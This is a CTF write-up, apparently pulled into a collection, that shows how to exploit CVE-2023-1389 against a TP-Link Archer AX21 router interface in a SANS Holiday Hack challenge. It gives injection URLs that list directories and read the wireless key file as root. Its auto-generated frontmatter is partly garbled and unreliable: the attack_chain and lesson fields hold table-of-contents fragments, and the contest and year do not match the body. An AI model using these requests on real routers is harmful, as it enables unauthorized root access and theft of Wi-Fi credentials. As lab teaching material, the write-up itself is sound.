---
title: "The Open Door"
contest: "Unknown CTF"
year: "2023"
difficulty: "medium"
vuln_type: "web_rce"
tags:
  - "Web"
  - "CVE"
  - "CommandInjection"
attack_chain: "/cgi-bin/luci/;stok=/locale?operation=write&country=US;<command> → /cgi-bin/luci/;stok=/locale?operation=write&country=US;ls%20/ → [Introduction](#introduction)"
key_payload: "|"
one_liner: "The Open Door"
lesson: "](#lessons%20learned)
7. [References](#References)"
quality: "medium"
full_path: "Unknown CTF-The Open Door.full.md"
meta_path: "Unknown CTF-The Open Door.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "The Open Door"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 4
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/JoeLipinski/CTF-Writeups/blob/main/markdown/SANS Holiday Hack Challenge '25/The Open Door.md"
wp_author: "JoeLipinski"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（JoeLipinski-CTF）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: JoeLipinski-CTF"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# The Open Door

> **Platform Name**: SANs Holiday Hack Challenge '25
> **Category**: #Web, #CVE, #CommandInjection
> **Author**: Joe Lipinski
---
## Table of Contents
1. [Introduction](#introduction)
2. [Setup](#Setup)
3. [Reconnaissance](#reconnaissance)
4. [Exploitation](#exploitation)
5. [Post-Exploitation/Flag](#Post-Exploitation/Flag)
6. [Lessons Learned](#lessons%20learned)
7. [References](#References)

---
## Introduction

**Objective:**
Exploit a known command injection vulnerability in a router's web interface to read a wireless configuration file containing the flag.

**Description:**
The challenge presents a router login page with a visible version number. Researching the version reveals CVE-2023-1389, a command injection vulnerability in the TP-Link Archer AX21 router's locale endpoint. The vulnerability allows unauthenticated command execution via a crafted GET request to `/cgi-bin/luci/`.

---
## Setup

- **Operating System:** Kali
- **Tools Used:** #Browser, #curl

---
## Reconnaissance

### Identify the Target
The router login page displays its model number and firmware version. Searching for this version number alongside "CVE" reveals:

- **CVE-2023-1389**: Unauthenticated command injection in TP-Link Archer AX21 via the `country` parameter in the locale endpoint

---
## Exploitation

### Command Injection via CVE-2023-1389
The vulnerability allows injecting shell commands into the `country` parameter of the locale write operation:

```
/cgi-bin/luci/;stok=/locale?operation=write&country=US;<command>
```

**Note:** The server output from the injected command is only visible after sending the request twice (refresh the page to see output).

### Enumerate the Filesystem
```
/cgi-bin/luci/;stok=/locale?operation=write&country=US;ls%20/
```

Configuration files are typically located in `/etc`. Navigate to it:

```
/cgi-bin/luci/;stok=/locale?operation=write&country=US;ls%20/etc/config
```

**Interesting Discoveries:**
- `wireless` — wireless configuration file

### Read the Wireless Configuration File
```
/cgi-bin/luci/;stok=/locale?operation=write&country=US;cat%20/etc/config/wireless
```

The file contains a `key` field with the flag value.

---
## Post-Exploitation/Flag

### Capturing the Flag
The flag is embedded in the `key` field of `/etc/config/wireless`.

---
## Lessons Learned

- **CVE research on version numbers**: When a target exposes its software version, immediately search for known CVEs. A version number on a login page is a free recon gift.
- **CVE-2023-1389 specifics**: This vulnerability requires no authentication and affects the `/cgi-bin/luci/` endpoint. The semicolon before `stok=` bypasses the token requirement; the injected command runs as root on the router.
- **Delayed output is a hint**: The need to submit twice before seeing output is characteristic of blind or semi-blind command injection — the command runs on the first request; the result surfaces on the second.
- **`/etc/config/` on OpenWrt routers**: TP-Link routers running OpenWrt store all configuration (including wireless keys) in flat files under `/etc/config/`. This is a well-known target directory for post-exploitation.

---
## References
- [CVE-2023-1389 – NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-1389)
- [CVE-2023-1389 write-up – cve.news](https://www.cve.news/cve-2023-1389/)
- [OpenWrt `/etc/config/wireless` format](https://openwrt.org/docs/guide-user/network/wifi/basic)
- [MITRE ATT&CK T1059 – Command and Scripting Interpreter](https://attack.mitre.org/techniques/T1059/)

---
**Disclaimer**
This write-up is for educational purposes only. Always obtain proper authorization before testing or exploiting any system.
